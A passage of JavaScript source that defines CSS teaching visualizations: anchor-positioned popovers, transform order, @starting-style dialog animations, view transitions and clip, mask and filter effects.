            { value: "ua-bug", label: "Baseline Bug: Unreset UA margin: auto on [popover]" },
        ],
        build(opt = "clean") {
            const view = (btnY, menu, cap) => {
                const boxes = [[60, btnY, 240, 32, "Select Region button", "n-act"]];
                if (menu) boxes.push(menu);
                return sketch(250, boxes, [[380, 18, cap], [60, 244, "bottom edge of the viewport", "start"]]);
            };
            if (opt === "ua-bug") {
                const rule = (marks) => codeHTML([".region-menu {", "    position: fixed;", "    position-anchor: --region-btn;", "    top: anchor(bottom);", "    left: anchor(left);", "    /* margin and inset not reset */", "}"], marks);
                return pairs([
                    [view(40, null, "Goal: open the list right under the button"),
                        "The <code>[popover]</code> list should open under the left edge of the button."],
                    [codeHTML(["/* browser default */", "[popover] {", "    position: fixed;", "    inset: 0;", "    margin: auto;", "}"], { 3: "is-act", 4: "is-act" }),
                        "The browser already styles every popover with <code>inset: 0; margin: auto</code>, which centers it in the viewport."],
                    [rule({ 3: "is-act", 4: "is-act" }),
                        "The author rule overrides <code>top</code> and <code>left</code> with anchor values."],
                    [one("Cascade result", [["top: anchor(bottom)  (author)", "is-done"], ["left: anchor(left)  (author)", "is-done"], ["right: 0; bottom: 0  (still UA)", "is-out"], ["margin: auto  (still UA)", "is-out"]]),
                        "Only two of the four insets changed. <code>right: 0</code>, <code>bottom: 0</code> and <code>margin: auto</code> are still active."],
                    [view(40, [300, 120, 220, 50, "menu centered in leftover", "n-out"], "margin: auto centers the box again"),
                        "<code>margin: auto</code> centers the menu in the space between the anchor edges and the viewport edges. It floats away from the button."],
                    [one("Why it is easy to miss", [["the anchor() values are valid and applied", "is-done"], ["no error in the console", "is-cmp"], ["the cause is in the browser's stylesheet", "is-out"]]),
                        "The author CSS looks correct on its own. Check the computed <code>margin</code> in DevTools to see the leftover <code>auto</code>."],
                    [codeHTML([".region-menu {", "    margin: 0;", "    inset: auto;", "    top: anchor(bottom);", "    left: anchor(left);", "}"], { 1: "is-act", 2: "is-act" }),
                        "Reset first: <code>margin: 0</code> and <code>inset: auto</code>, then set the two anchor insets. <code>inset</code> must come before them."],
                    [view(40, [60, 76, 240, 50, "menu", "n-done"], "After the reset"),
                        "<b>Conclusion.</b> When you place a <code>[popover]</code> with <code>anchor()</code>, reset the browser's <code>margin</code> and <code>inset</code> defaults."],
                ]);
            }
            const rule = (marks) => codeHTML([".region-menu {", "    margin: 0;", "    inset: auto;", "    top: calc(anchor(bottom) + 6px);", "    left: anchor(left);", "    min-inline-size: anchor-size(width);", "    position-try-fallbacks: flip-block;", "}"], marks);
            return pairs([
                [codeHTML(['<button popovertarget="region-popover">eu-central-1</button>', '<div id="region-popover" popover="auto">...</div>'], { 0: "is-act" }),
                    "HTML opens the list: <code>popovertarget</code> and <code>popover=\"auto\"</code> give Top Layer and light dismiss without JavaScript."],
                [rule({ 1: "is-act", 2: "is-act" }),
                    "Clear the browser's popover defaults <code>margin: auto</code> and <code>inset: 0</code>, so the anchor values decide the position."],
                [view(40, [60, 78, 180, 50, "menu", "n-done"], "top = anchor(bottom) + 6px, left = anchor(left)"),
                    "The list opens <code>6px</code> below the button with their left edges aligned."],
                [view(40, [60, 78, 240, 50, "menu: same width", "n-done"], "min-inline-size: anchor-size(width)"),
                    "<code>anchor-size(width)</code> makes the list at least as wide as the button, even when the button label changes."],
                [view(196, [60, 234, 240, 16, "", "n-out"], "Button near the bottom: no room below"),
                    "Near the bottom edge the list below the button would run off the screen."],
                [view(196, [60, 140, 240, 50, "menu flipped above", "n-done"], "position-try-fallbacks: flip-block"),
                    "<code>flip-block</code> mirrors the placement: the list now sits <code>6px</code> above the button."],
                [one("Fallback and repeated anchors", [["@supports (anchor-name: --a): older browsers keep a centered popover", "is-act"], [".user-row { anchor-scope: --row-avatar }", "is-act"], ["each row's card finds its own avatar", "is-done"]]),
                    "Wrap the anchor rules in <code>@supports</code>. In repeated rows, <code>anchor-scope</code> stops every card from tethering to the same avatar."],
                [rule({ 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-done", 5: "is-done", 6: "is-done" }),
                    "<b>Conclusion.</b> Reset the defaults, set the anchor insets and width, and add <code>flip-block</code>: a tethered menu with no positioning JavaScript."],
            ]);
        },
    };
});

/* ==========================================================================
   UNITS 6, 7 & 8 — ADVANCED: TRANSFORMS, @STARTING-STYLE, SCROLL/VIEW
   TRANSITIONS, FILTERS, FLIP & CWV, OKLCH, VARIABLE FONTS, @PROPERTY,
   SHADOW DOM, FORCED-COLORS, SECURITY, DEVTOOLS & DEFENSIVE CSS (Topics 30–45)
   ========================================================================== */

window.COURSE_VIZ_PLUGINS.push((api) => {
    const {
        VIZ,
        cellsHTML,
        barsHTML,
        dataGridHTML,
        svgHTML,
        boxHTML,
        bandHTML,
        arrowHTML,
        panesHTML,
        timelineHTML,
        scene,
        rowHTML,
        stackHTML,
        capHTML,
        codeHTML,
    } = api;

    const layoutStageSVG = (W, H, outerLabel, boxes) => {
        let s = bandHTML(12, 10, W - 24, H - 20, outerLabel);
        boxes.forEach((b) => {
            s += boxHTML(b.x, b.y, b.w, b.h, b.label, b.state || "n-idle", b.sub || "");
        });
        return svgHTML(W, H, s);
    };

    const trace = (steps) => steps.map((st) => ({ stage: st.stage, note: st.note }));

    /* Like rowHTML, but a chip marked "is-bad" is red without the strike-through of .chip.is-out. */
    const factRow = (label, items) =>
        rowHTML(
            label,
            `<div class="chips">${items
                .map((it) =>
                    it.c === "is-bad"
                        ? `<span class="pane-item is-out">${esc(it.t)}</span>`
                        : `<span class="chip${it.c ? ` ${it.c}` : ""}">${esc(it.t)}</span>`
                )
                .join("")}</div>`
        );

    /* Frame list from [stage, note] pairs (Topics 30-33) */
    const duo = (list) => list.map(([stage, note]) => ({ stage, note }));
    const card = (title, items) => panesHTML([{ title, items: items.map(([text, cls]) => ({ text, cls })) }]);
    const draw = (H, boxes, caps = [], extra = "") =>
        svgHTML(
            760,
            H,
            extra +
            boxes.map((b) => boxHTML(b[0], b[1], b[2], b[3], b[4], b[5] || "n-idle")).join("") +
            caps.map((c) => capHTML(c[0], c[1], c[2], c[3] || "middle")).join("")
        );

    /* Screen plane for transforms: the start centre is at (300, 60); 100px is drawn as 140 units */
    const plane = (pos, axis, cap, state = "n-act") => {
        const [px, py] = [300 + pos[0] * 1.4, 60 + pos[1] * 1.4];
        const [ax, ay] = axis === "down" ? [px, py + 62] : [px + 92, py];
        const sx = axis === "down" ? px : px + 46;
        const sy = axis === "down" ? py + 20 : py;
        return draw(
            285,
            [[px - 45, py - 18, 90, 36, "box", state]],
            [[380, 16, cap], [px - 55, py + 4, `(${pos[0]}, ${pos[1]})`, "end"], [ax + 8, ay + (axis === "down" ? 12 : -8), "local +X", "start"]],
            arrowHTML(sx, sy, ax, ay, "e-act")
        );
    };

    VIZ["t30-transforms-3d"] = {
        title: "Transform Matrix Non-Commutativity: translateX -> rotate vs rotate -> translateX",
        legend: [["lg-act", "current position and local axis"], ["lg-done", "final screen position"]],
        options: [
            { value: "tr-rot", label: "translateX(100px) rotate(90deg) -> Lands at (100, 0)" },
            { value: "rot-tr", label: "rotate(90deg) translateX(100px) -> Lands at (0, 100)!" },
        ],
        build(opt = "tr-rot") {
            const threeD = card("3D flip card checklist", [["scene: perspective: 1000px", "is-act"], ["rotating card: transform-style: preserve-3d", "is-act"], ["both faces: backface-visibility: hidden", "is-act"], ["back face: rotateY(180deg)", "is-done"]]);
            const threeNote = "In 3D, <code>+Z</code> points at you. Without <code>perspective</code>, <code>rotateY(45deg)</code> looks like a flat squash, and without <code>preserve-3d</code> children are flattened.";
            if (opt === "rot-tr") {
                const code = codeHTML([".box { transform: rotate(90deg) translateX(100px); }"], { 0: "is-act" });
                return duo([
                    [plane([0, 0], "right", "Layout has placed the box; offset = (0, 0)"),
                        "The box starts at offset <code>(0, 0)</code>. Its local <code>+X</code> axis points right, and screen <code>+Y</code> points down."],
                    [code,
                        "The same two functions in the other order. Read them left to right as changes to the box's own axes."],
                    [plane([0, 0], "down", "rotate(90deg): turns in place"),
                        "First <code>rotate(90deg)</code> turns the box clockwise. Its local <code>+X</code> now points <b>down</b>."],
                    [plane([0, 50], "down", "translateX(100px): halfway along local +X"),
                        "Now <code>translateX(100px)</code> moves along the <b>local</b> X axis, so the box travels down the screen."],
                    [plane([0, 100], "down", "Final position (0, 100)", "n-done"),
                        "The box ends at <code>(0, 100)</code>, not <code>(100, 0)</code>."],
                    [card("Layout does not change", [["neighbours move by 0px", "is-done"], ["transform is applied after layout", "is-done"]]),
                        "Only the painted picture moves. The space reserved for the box stays at its original place."],
                    [codeHTML([".box {", "    translate: 100px;", "    rotate: 90deg;", "}"], { 1: "is-act", 2: "is-act" }),
                        "The separate properties have a fixed order: <code>translate</code>, then <code>rotate</code>, then <code>scale</code>, then <code>transform</code>. This always lands at <code>(100, 0)</code>."],
                    [plane([100, 0], "down", "Individual properties: translate first", "n-done"),
                        "<b>Conclusion.</b> Order matters inside <code>transform</code>: here it lands at <code>(0, 100)</code>. The individual properties use one fixed order."],
                ]);
            }
            return duo([
                [plane([0, 0], "right", "Layout has placed the box; offset = (0, 0)"),
                    "The box starts at offset <code>(0, 0)</code>. Its local <code>+X</code> axis points right, and screen <code>+Y</code> points down."],
                [codeHTML([".box { transform: translateX(100px) rotate(90deg); }"], { 0: "is-act" }),
                    "Read the functions left to right. Each one works in the box's own coordinate system."],
                [plane([50, 0], "right", "translateX(100px): halfway"),
                    "First <code>translateX(100px)</code> slides the box along <code>+X</code>, still horizontal."],
                [plane([100, 0], "right", "Origin has moved to (100, 0)"),
                    "The box and its axes are now at <code>(100, 0)</code>."],
                [plane([100, 0], "down", "rotate(90deg): spins around its own centre", "n-done"),
                    "Then <code>rotate(90deg)</code> spins it in place. It ends at <code>(100, 0)</code>, with local <code>+X</code> pointing down."],
                [card("Layout does not change", [["neighbours move by 0px", "is-done"], ["transform is applied after layout", "is-done"]]),
                    "Neighbouring elements never move. The transform only changes how this box is drawn."],
                [threeD, threeNote],
                [plane([100, 0], "down", "translateX then rotate: (100, 0)", "n-done"),
                    "<b>Conclusion.</b> <code>translateX(100px) rotate(90deg)</code> lands at <code>(100, 0)</code>. Reversing the two lands at <code>(0, 100)</code>."],
            ]);
        },
    };

    VIZ["q30-transform-order-3d"] = {
        title: "Centered Button Hover Bug: Overwriting transform vs Standalone translate + scale",
        legend: [["lg-out", "off center"], ["lg-done", "centered"], ["lg-act", "pointer / state change"]],
        options: [
            { value: "individual", label: "Optimal: translate: -50% -50% + :hover { scale: 1.08 }" },
            { value: "overwrite", label: "Baseline Bug: :hover { transform: scale(1.08) }" },
        ],
        build(opt = "individual") {
            /* 120x44 button on a video; (380, 110) is the centre of the video */
            const video = (dx, dy, w, h, label, state, cap) =>
                draw(230, [[380 + dx - w / 2, 110 + dy - h / 2, w, h, label, state]], [[380, 18, cap], [380, 214, "+ marks the centre of the video"], [380, 114, "+"]].slice(0, state === "n-done" ? 2 : 3), bandHTML(200, 30, 360, 164, "video"));
            if (opt === "overwrite") {
                const code = (marks) => codeHTML([".play-btn {", "    top: 50%; left: 50%;", "    transform: translate(-50%, -50%);", "}", ".play-btn:hover {", "    transform: scale(1.08);", "}"], marks);
                return duo([
                    [video(60, 22, 120, 44, "Play Demo", "n-act", "top: 50%; left: 50% only"),
                        "<code>top</code> and <code>left</code> put the button's top-left corner at the centre, so the <code>120x44</code> button sits <code>60px</code> right and <code>22px</code> down."],
                    [video(0, 0, 120, 44, "Play Demo", "n-done", "translate(-50%, -50%) applied"),
                        "<code>translate(-50%, -50%)</code> shifts it back by half its own size. Resting state: dead centre."],
                    [code({ 5: "is-act" }),
                        "The hover rule sets <code>transform</code> again, this time to <code>scale(1.08)</code>."],
                    [card("Cascade: one property, one winner", [["transform: translate(-50%, -50%)", "is-out"], ["transform: scale(1.08)", "is-act"]]),
                        "<code>transform</code> is a single property. The hover value <b>replaces</b> the whole list, so the translate is gone."],
                    [video(60, 22, 130, 48, "Play Demo", "n-out", "Hovered: jumps down and right"),
                        "The button jumps <code>60px</code> right and <code>22px</code> down, and grows by <code>8%</code>."],
                    [video(60, 22, 130, 48, "pointer outside", "n-out", "The pointer may no longer be over it"),
                        "If the pointer is now outside the button, hover ends and it jumps back. Then hover starts again: flicker."],
                    [codeHTML([".play-btn:hover {", "    transform: translate(-50%, -50%) scale(1.08);", "}"], { 1: "is-cmp" }),
                        "Repeating the translate would work, but every state rule must then copy the positioning value."],
                    [codeHTML([".play-btn       { translate: -50% -50%; }", ".play-btn:hover { scale: 1.08; }"], { 0: "is-done", 1: "is-done" }),
                        "<b>Conclusion.</b> Keep centring in <code>translate</code> and hover effects in <code>scale</code>, so one state cannot erase the other."],
                ]);
            }
            const code = (marks) => codeHTML([".play-btn {", "    inset-block-start: 50%; inset-inline-start: 50%;", "    translate: -50% -50%;", "    scale: 1;", "    transition: scale 160ms;", "}", ".play-btn:hover  { scale: 1.08; }", ".play-btn:active { scale: 0.96; }"], marks);
            return duo([
                [video(60, 22, 120, 44, "Play Demo", "n-act", "Insets 50% 50%: corner at the centre"),
                    "The two insets put the button's top-left corner at the centre of the video."],
                [code({ 2: "is-act" }),
                    "Centring lives in its own property: <code>translate: -50% -50%</code>."],
                [video(0, 0, 120, 44, "Play Demo", "n-done", "Resting: centred"),
                    "The button moves back by <code>60px</code> and <code>22px</code> and sits dead centre."],
                [code({ 6: "is-act" }),
                    "Hover changes only <code>scale</code>. No rule touches <code>translate</code>."],
                [video(0, 0, 130, 48, "Play Demo", "n-done", "Hover: scale 1.08"),
                    "The button grows around its centre and stays centred under the pointer."],
                [video(0, 0, 115, 42, "Play Demo", "n-done", "Active: scale 0.96"),
                    "While pressed, <code>scale: 0.96</code> shrinks it slightly. The centre does not move."],
                [card("Composed in a fixed order", [["1. translate: -50% -50%", "is-done"], ["2. rotate: none", ""], ["3. scale: current state value", "is-act"], ["4. transform: none", ""]]),
                    "The browser combines <code>translate</code>, <code>rotate</code>, <code>scale</code> and then <code>transform</code>, so each can be set by a different rule."],
                [code({ 2: "is-done", 6: "is-done", 7: "is-done" }),
                    "<b>Conclusion.</b> Separate <code>translate</code> and <code>scale</code> properties let base, hover and active states work together."],
            ]);
        },
    };

    VIZ["t31-starting-style-keyframes"] = {
        title: "Animating display: none & Top Layer With @starting-style + allow-discrete",
        legend: [["lg-act", "changing now"], ["lg-done", "settled value"], ["lg-cmp", "discrete value waiting"]],
        build() {
            const state = (time, display, layer, opacity, scale, cls = ["", "", "", ""]) =>
                card(time, [[`display: ${display}`, cls[0]], [`Top Layer: ${layer}`, cls[1]], [`opacity: ${opacity}`, cls[2]], [`scale: ${scale}`, cls[3]]]);
            return duo([
                [state("Closed", "none", "no", "0", "0.95"),
                    "A closed <code>&lt;dialog&gt;</code> has <code>display: none</code>, so it has no box at all."],
                [state("showModal(), the naive way", "block", "yes", "1", "1", ["is-act", "is-act", "is-out", "is-out"]),
                    "Without extra rules the new box has no earlier style to start from. It appears at full opacity at once."],
                [codeHTML(["dialog[open] { opacity: 1; scale: 1; }", "@starting-style {", "    dialog[open] { opacity: 0; scale: 0.95; }", "}"], { 2: "is-act" }),
                    "<code>@starting-style</code> gives the values to start from on the first frame. Write it <b>after</b> the <code>[open]</code> rule, because both have equal specificity."],
                [state("Open: first frame", "block", "yes", "0", "0.95", ["is-done", "is-done", "is-act", "is-act"]),
                    "The box enters the render tree in the Top Layer with <code>opacity: 0</code> and <code>scale: 0.95</code>."],
                [state("Open: 0 to 200ms", "block", "yes", "0 to 1", "0.95 to 1", ["is-done", "is-done", "is-act", "is-act"]),
                    "The <code>transition</code> moves opacity and scale to their open values over <code>200ms</code>."],
                [codeHTML(["transition:", "    opacity 200ms,", "    scale 200ms,", "    overlay 200ms allow-discrete,", "    display 200ms allow-discrete;"], { 3: "is-act", 4: "is-act" }),
                    "Closing needs <code>allow-discrete</code>. It lets <code>display</code> and <code>overlay</code> (Top Layer) take part in the transition."],
                [state("close(): 0 to 200ms", "block (held)", "yes (held)", "1 to 0", "1 to 0.95", ["is-cmp", "is-cmp", "is-act", "is-act"]),
                    "After <code>close()</code> the values fade out, while <code>display</code> and the Top Layer are kept until the time is over."],
                [state("At 200ms", "none", "no", "0", "0.95", ["is-done", "is-done", "is-done", "is-done"]),
                    "Only now do <code>display</code> and <code>overlay</code> flip. The box leaves the render tree after it is already invisible."],
                [card("Same toolbox", [["@keyframes + fill-mode backwards: staggered entries", ""], ["linear(): spring-like curves", ""], ["steps(): frame-by-frame jumps", ""]]),
                    "For repeated or multi-step motion use <code>@keyframes</code>. <code>linear()</code> and <code>steps()</code> shape the timing."],
                [state("Reopened and closed again", "follows [open]", "follows [open]", "eases both ways", "eases both ways", ["is-done", "is-done", "is-done", "is-done"]),
                    "<b>Conclusion.</b> <code>@starting-style</code> animates the entry and <code>allow-discrete</code> on <code>display</code> and <code>overlay</code> animates the exit, with no JavaScript timers."],
            ]);
        },
    };

    VIZ["q31-dialog-discrete-anim"] = {
        title: "Dialog Exit Bugs: Missing overlay allow-discrete vs Complete Discrete Pair",
        legend: [["lg-out", "snaps or clips"], ["lg-done", "smooth step"], ["lg-act", "changing now"]],
        options: [
            { value: "complete", label: "Optimal: @starting-style After [open] + display & overlay allow-discrete" },
            { value: "snap", label: "Baseline: Naive transition: opacity 200ms Alone" },
        ],
        build(opt = "complete") {
            const line = (cap, marks) =>
                timelineHTML(760, marks.map(([label, items]) => ({ label, marks: items })), [{ at: 0, label: "0ms" }, { at: 0.5, label: "100ms" }, { at: 1, label: "200ms" }]) + card(cap[0], [[cap[1], cap[2]]]);
            const full = (label, state) => [{ at: 0, width: 1, label, state }];
            if (opt === "snap") {
                const code = (marks) => codeHTML([".dlg-snap { opacity: 0; transition: opacity 200ms ease; }", ".dlg-snap[open] { opacity: 1; }"], marks);
                return duo([
                    [code({}),
                        "Only <code>opacity</code> has a transition. There is no <code>@starting-style</code> and no <code>allow-discrete</code>."],
                    [card("showModal()", [["before: display: none, no box", ""], ["after: display: block, opacity: 1", "is-act"], ["no earlier style to start from", "is-out"]]),
                        "The box is new, so there is nothing to transition from. The dialog snaps open."],
                    [code({ 1: "is-act" }),
                        "On <code>close()</code> the <code>[open]</code> rule stops matching and opacity heads back to <code>0</code>."],
                    [line(["close()", "display: none applies at 0ms, so the fade is never seen", "is-out"], [["display", full("none", "n-out")], ["opacity", full("fade not visible", "n-idle")]]),
                        "But <code>display</code> changes to <code>none</code> immediately. The dialog vanishes before the fade can show."],
                    [codeHTML(["transition:", "    opacity 200ms,", "    display 200ms allow-discrete;", "    /* overlay missing */"], { 2: "is-act", 3: "is-out" }),
                        "A partial fix delays only <code>display</code>."],
                    [line(["Partial fix", "leaves the Top Layer at 0ms: ::backdrop is lost, page content may cover it", "is-out"], [["display", full("block", "n-done")], ["overlay", full("none", "n-out")]]),
                        "Without <code>overlay</code> the dialog leaves the Top Layer at once. It fades without its backdrop and can be covered or clipped."],
                    [codeHTML(["@starting-style { .dlg[open] { opacity: 0; } }", ".dlg[open] { opacity: 1; }  /* later: wins */"], { 0: "is-out", 1: "is-act" }),
                        "Another trap: <code>@starting-style</code> written <b>before</b> <code>[open]</code> loses to it, so the entry still snaps."],
                    [card("All four pieces", [["@starting-style after the [open] rule", "is-done"], ["opacity transition", "is-done"], ["display allow-discrete", "is-done"], ["overlay allow-discrete", "is-done"]]),
                        "<b>Conclusion.</b> A smooth dialog needs a starting style for entry, and both <code>display</code> and <code>overlay</code> with <code>allow-discrete</code> for exit."],
                ]);
            }
            const code = (marks) => codeHTML([".dlg { opacity: 0; scale: 0.95; }", ".dlg[open] { opacity: 1; scale: 1; }", "@starting-style {", "    .dlg[open] { opacity: 0; scale: 0.95; }", "}"], marks);
            return duo([
                [code({ 0: "is-act" }),
                    "The closed rule is also the target of the exit: <code>opacity: 0; scale: 0.95</code>."],
                [code({ 1: "is-done", 3: "is-act" }),
                    "<code>@starting-style</code> comes after <code>.dlg[open]</code>, so it wins on the very first frame."],
                [codeHTML(["transition: opacity 200ms, scale 200ms,", "    overlay 200ms allow-discrete,", "    display 200ms allow-discrete;"], { 1: "is-act", 2: "is-act" }),
                    "The dialog and its <code>::backdrop</code> both transition <code>overlay</code> and <code>display</code> discretely."],
                [line(["showModal()", "starts at opacity 0 and scale 0.95", "is-act"], [["display", full("block", "n-done")], ["overlay", full("top layer", "n-done")], ["opacity", full("0 to 1", "n-act")]]),
                    "Opening: the box is in the Top Layer at once, and opacity and scale rise over <code>200ms</code>."],
                [card("Open", [["opacity: 1, scale: 1", "is-done"], ["::backdrop rgb(5 8 12 / 0.72)", "is-done"]]),
                    "The dialog and its dimmed backdrop are fully visible."],
                [line(["close() or Escape", "display and overlay are held until 200ms", "is-done"], [["display", full("block, held", "n-cmp")], ["overlay", full("top layer, held", "n-cmp")], ["opacity", full("1 to 0", "n-act")]]),
                    "Closing: the fade runs while the dialog and backdrop stay in the Top Layer."],
                [card("At 200ms", [["display: none", "is-done"], ["dialog and ::backdrop leave the Top Layer", "is-done"]]),
                    "Both discrete values flip only after the dialog is already invisible."],
                [card("Reopen during the fade", [["the transition turns back from the current value", "is-done"], ["no setTimeout or closing class", "is-done"]]),
                    "<b>Conclusion.</b> Entry and exit are pure CSS: <code>@starting-style</code> after <code>[open]</code>, plus <code>display</code> and <code>overlay</code> with <code>allow-discrete</code>."],
            ]);
        },
    };

    VIZ["t32-scroll-view-transitions"] = {
        title: "Off-Main-Thread Scroll Timelines & View Transition Snapshot Morphing",
        legend: [["lg-act", "capturing or scrolling"], ["lg-done", "animated result"]],
        build() {
            const bar = (pct, cap) =>
                draw(110, [[80, 40, Math.max(14, 6 * pct), 20, "", "n-done"]], [[380, 22, cap], [80, 88, "0%", "start"], [680, 88, "100%", "end"]], bandHTML(72, 32, 616, 36, ""));
            const morph = (boxes, cap) => draw(200, boxes, [[380, 18, cap]]);
            return duo([
                [bar(0, "scroll position 0: scaleX(0)"),
                    "A normal <code>@keyframes</code> animation runs on a clock. <code>animation-timeline: scroll()</code> replaces the clock with scroll position."],
                [bar(50, "halfway down the page: scaleX(0.5)"),
                    "Halfway down, the animation is at <code>50%</code>. Scrolling back reverses it. No <code>scroll</code> listener is needed."],
                [bar(100, "end of the page: scaleX(1)"),
                    "At the bottom it is at <code>100%</code>. Because only <code>transform</code> changes, it can run off the main thread."],
                [codeHTML(["animation: reveal auto linear both;", "animation-timeline: view();", "animation-range: entry 0% entry 100%;"], { 1: "is-act", 2: "is-act" }),
                    "<code>view()</code> follows one element through the viewport instead. This range runs only while the element is entering."],
                [morph([[60, 60, 110, 70, "thumbnail", "n-act"]], "startViewTransition(): capture the old state"),
                    "Now page changes. The browser takes a snapshot of the element named <code>album-cover</code> before anything is updated."],
                [codeHTML(["document.startViewTransition(() => {", "    showDetailPage();", "});"], { 1: "is-act" }),
                    "Your callback updates the DOM. Rendering is held while it runs."],
                [morph([[60, 60, 110, 70, "old snapshot", "n-act"], [420, 40, 260, 140, "new state (live)", "n-done"]], "capture the new state"),
                    "The new <code>album-cover</code> is captured with its new position and size."],
                [codeHTML(["::view-transition", "  ::view-transition-group(album-cover)", "    ::view-transition-image-pair(album-cover)", "      ::view-transition-old(album-cover)", "      ::view-transition-new(album-cover)"], { 1: "is-act" }),
                    "A temporary pseudo-element tree is built in the Top Layer. The group is what moves and resizes."],
                [morph([[240, 50, 185, 105, "old fades, new appears", "n-act"]], "the group moves and grows while the images cross-fade"),
                    "Position and size change step by step while the old image fades out and the new one fades in."],
                [morph([[420, 40, 260, 140, "detail hero", "n-done"]], "@view-transition { navigation: auto; } does this across pages"),
                    "<b>Conclusion.</b> Scroll timelines tie motion to scrolling, and view transitions morph between two states, within a page or across pages."],
            ]);
        },
    };

    VIZ["q32-scroll-view-morph"] = {
        title: "View Transitions Uniqueness Invariant: Duplicate Name Abort vs Per-ID + Class",
        legend: [["lg-out", "duplicate name"], ["lg-done", "unique name"], ["lg-act", "current step"]],
        options: [
            { value: "unique", label: "Optimal: Unique album-art-1 + view-transition-class: album-art" },
            { value: "dup", label: "Baseline Bug: 12 Cards Share view-transition-name: album-art" },
        ],
        build(opt = "unique") {
            if (opt === "dup") {
                const cards = (cls, tags = {}) => cellsHTML(["album-art", "album-art", "album-art", "..."], { 0: cls, 1: cls, 2: cls }, tags);
                return duo([
                    [codeHTML([".album-thumb { view-transition-name: album-art; }", ".album-hero  { view-transition-name: album-art; }"], { 0: "is-act" }),
                        "The goal: a clicked thumbnail morphs into the hero on <code>/albums/42</code> by sharing the name <code>album-art</code>."],
                    [cards("is-act"),
                        "The static class rule matches all <code>12</code> visible cards, not only the clicked one."],
                    [card("User clicks card 42", [["a view transition starts", "is-act"], ["capture every named element", "is-act"]]),
                        "The transition begins by capturing the old state of each named element."],
                    [cards("is-out", { 0: "same!", 1: "same!", 2: "same!" }),
                        "Twelve visible elements claim <code>album-art</code>. A name must identify exactly one."],
                    [card("Browser result", [["InvalidStateError: duplicate name", "is-out"], ["the whole animation is skipped", "is-out"], ["the DOM update or navigation still happens", "is-done"]]),
                        "The page changes instantly. Nothing is broken except that there is no animation at all."],
                    [card("Which box would morph?", [["card 1 to hero?", "is-cmp"], ["card 42 to hero?", "is-cmp"], ["no way to choose", "is-out"]]),
                        "The browser cannot pick one of the twelve as the partner of the hero."],
                    [cellsHTML(["album-art-41", "album-art-42", "album-art-43", "..."], { 0: "is-done", 1: "is-done", 2: "is-done" }),
                        "The fix is one name per album. The hero on <code>/albums/42</code> uses <code>album-art-42</code>."],
                    [codeHTML(['<img style="view-transition-name: album-art-42">'], { 0: "is-done" }),
                        "<b>Conclusion.</b> A <code>view-transition-name</code> must be unique among the elements visible at that moment."],
                ]);
            }
            const cards = (cls, mid = cls) => cellsHTML(["album-art-41", "album-art-42", "album-art-43", "..."], { 0: cls, 1: mid, 2: cls });
            return duo([
                [codeHTML(['<img class="album-thumb" style="view-transition-name: album-art-41">', '<img class="album-thumb" style="view-transition-name: album-art-42">'], { 1: "is-act" }),
                    "Each thumbnail gets a name built from its album id."],
                [cards("is-done"),
                    "All visible names are different, so capture can succeed."],
                [codeHTML([".album-thumb { view-transition-class: album-art; }"], { 0: "is-act" }),
                    "The names differ, but a shared <code>view-transition-class</code> groups them for styling."],
                [codeHTML(["::view-transition-group(*.album-art) {", "    animation-duration: 280ms;", "}"], { 0: "is-act" }),
                    "One selector sets the timing for every album. You do not need a rule per id."],
                [codeHTML(["@view-transition { navigation: auto; }"], { 0: "is-act" }),
                    "Both <code>/albums</code> and <code>/albums/42</code> opt in, so a normal link navigation between them is animated."],
                [cards("is-idle", "is-act"),
                    "The user clicks album <code>42</code>. Its old position and size are captured under <code>album-art-42</code>."],
                [draw(190, [[60, 60, 110, 70, "thumbnail 42", "n-act"], [420, 30, 260, 140, "hero: album-art-42", "n-done"]], [[380, 18, "same name on both pages"]], arrowHTML(182, 96, 408, 96, "e-act")),
                    "The hero on the next page has the same name, so the two are paired and the thumbnail morphs into it."],
                [card("Result", [["one match per name", "is-done"], ["one CSS rule for all 12 albums", "is-done"], ["no JavaScript needed for the page-to-page case", "is-done"]]),
                    "<b>Conclusion.</b> Give each item a unique <code>view-transition-name</code> and style them together with <code>view-transition-class</code>."],
            ]);
        },
    };

    VIZ["t33-clip-mask-filters"] = {
        title: "Alpha Contour drop-shadow(), Feathered mask-image & Equal-Vertex clip-path",
        legend: [["lg-done", "clean result"], ["lg-out", "clipped or wrong"], ["lg-act", "current technique"]],
        build() {
            return duo([
                [card("box-shadow on a transparent shape", [["traces the border box", "is-out"], ["ignores the logo's or triangle's outline", "is-out"]]),
                    "<code>box-shadow</code> always follows the rectangular border box (and its <code>border-radius</code>), even behind a transparent PNG."],
                [card("filter: drop-shadow(0 8px 16px ...)", [["reads the alpha of what was painted", "is-act"], ["shadow hugs the real outline", "is-done"]]),
                    "<code>drop-shadow()</code> follows the visible pixels, so cut-outs and speech-bubble arrows get a correct shadow."],
                [codeHTML([".bubble-wrap { filter: drop-shadow(0 8px 16px rgb(0 0 0 / 0.4)); }", ".bubble      { clip-path: polygon(/* ... */); }"], { 0: "is-act" }),
                    "With <code>clip-path</code>, put the filter on a parent. On the same element the clip would cut the shadow off."],
                [card("backdrop-filter: blur(12px)", [["blurs what is painted behind", "is-act"], ["needs a see-through background", "is-act"], ["many stacked layers cost GPU time", "is-cmp"]]),
                    "<code>backdrop-filter</code> changes what is <b>behind</b> the element, which gives frosted glass."],
                [codeHTML([".a { clip-path: polygon(50% 0, 50% 0, 100% 100%, 0 100%); }", ".a:hover { clip-path: polygon(0 0, 100% 0, 100% 100%, 0 100%); }"], { 0: "is-act", 1: "is-done" }),
                    "Polygons animate smoothly only with the same number of points. The triangle repeats one point to have <code>4</code>, like the rectangle."],
                [card("Outside the polygon", [["not painted", "is-out"], ["does not receive clicks or hover", "is-out"]]),
                    "<code>clip-path</code> is a hard cut: the removed area is also gone for the pointer."],
                [codeHTML(["mask-image: linear-gradient(", "    to right, #000 calc(100% - 36px), transparent);"], { 1: "is-act" }),
                    "<code>mask-image</code> is soft: the last <code>36px</code> fade to transparent over any background, with no coloured overlay."],
                [draw(150, [[90, 36, 320, 80, "", "n-act"], [163, 42, 174, 68, "300x300 box", "n-done"]], [[380, 20, "aspect-ratio: 1 / 1; object-fit: cover"], [250, 136, "image scaled from 1600x900 to 533x300"], [430, 80, "crops 116.7px on each side", "start"]]),
                    "<code>object-fit: cover</code> scales a <code>1600x900</code> image to <code>533x300</code> to fill a <code>300x300</code> box, then crops the sides without stretching."],
                [card("Pick the tool", [["shadow around a shape: drop-shadow on a parent", "is-done"], ["hard edge: clip-path", "is-done"], ["soft edge: mask-image", "is-done"], ["uniform tiles: aspect-ratio + object-fit", "is-done"]]),
